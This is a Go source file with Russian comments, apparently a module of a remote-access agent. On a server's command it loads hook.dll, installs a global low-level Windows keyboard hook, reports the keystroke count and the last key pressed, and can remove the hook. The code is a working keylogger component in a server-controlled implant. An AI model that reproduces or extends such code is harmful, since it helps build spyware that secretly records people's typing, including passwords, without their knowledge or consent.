// Пакет hooks реализует глобальную ловушку клавиатуры через hook.dll.
//
// Агент по команде сервера подгружает hook.dll (WH_KEYBOARD_LL),
// ставит хук, читает статистику нажатий и может снять хук.
package hooks

import (
	"path/filepath"
	"sync"
	"syscall"
)

var (
	mu      sync.Mutex
	hookDLL *syscall.DLL
	active  bool
)

// Start загружает hook.dll и устанавливает глобальный хук клавиатуры.
func Start(path string) map[string]any {
	mu.Lock()
	defer mu.Unlock()

	abs, err := filepath.Abs(path)
	if err != nil {
		return errResp(err.Error())
	}

	if hookDLL == nil {
		dll, err := syscall.LoadDLL(abs)
		if err != nil {
			return errResp(err.Error())
		}
		hookDLL = dll
	}

	installHook, err := hookDLL.FindProc("InstallHook")
	if err != nil {
		return errResp("InstallHook не найден: " + err.Error())
	}
	installHook.Call()
	active = true
	return map[string]any{"ok": true}
}

// Stop снимает хук и выгружает DLL из памяти (FreeLibrary).
func Stop() map[string]any {
	mu.Lock()
	defer mu.Unlock()

	if hookDLL == nil {
		return map[string]any{"ok": true, "note": "хук не был установлен"}
	}

	if proc, err := hookDLL.FindProc("UninstallHook"); err == nil {
		proc.Call()
	}
	hookDLL.Release()
	hookDLL = nil
	active = false
	return map[string]any{"ok": true}
}

// Stats возвращает текущую статистику ловушки.
func Stats() map[string]any {
	mu.Lock()
	defer mu.Unlock()

	if hookDLL == nil || !active {
		return map[string]any{"ok": true, "active": false, "count": 0, "last_key": 0}
	}

	getKeyCount, err1 := hookDLL.FindProc("GetKeyCount")
	getLastKey, err2 := hookDLL.FindProc("GetLastKey")
	if err1 != nil || err2 != nil {
		return errResp("GetKeyCount/GetLastKey не найдены")
	}

	count, _, _ := getKeyCount.Call()
	lastKey, _, _ := getLastKey.Call()
	return map[string]any{
		"ok":       true,
		"active":   true,
		"count":    int(count),
		"last_key": int(lastKey),
	}
}

func errResp(msg string) map[string]any {
	return map[string]any{"ok": false, "error": msg}
}
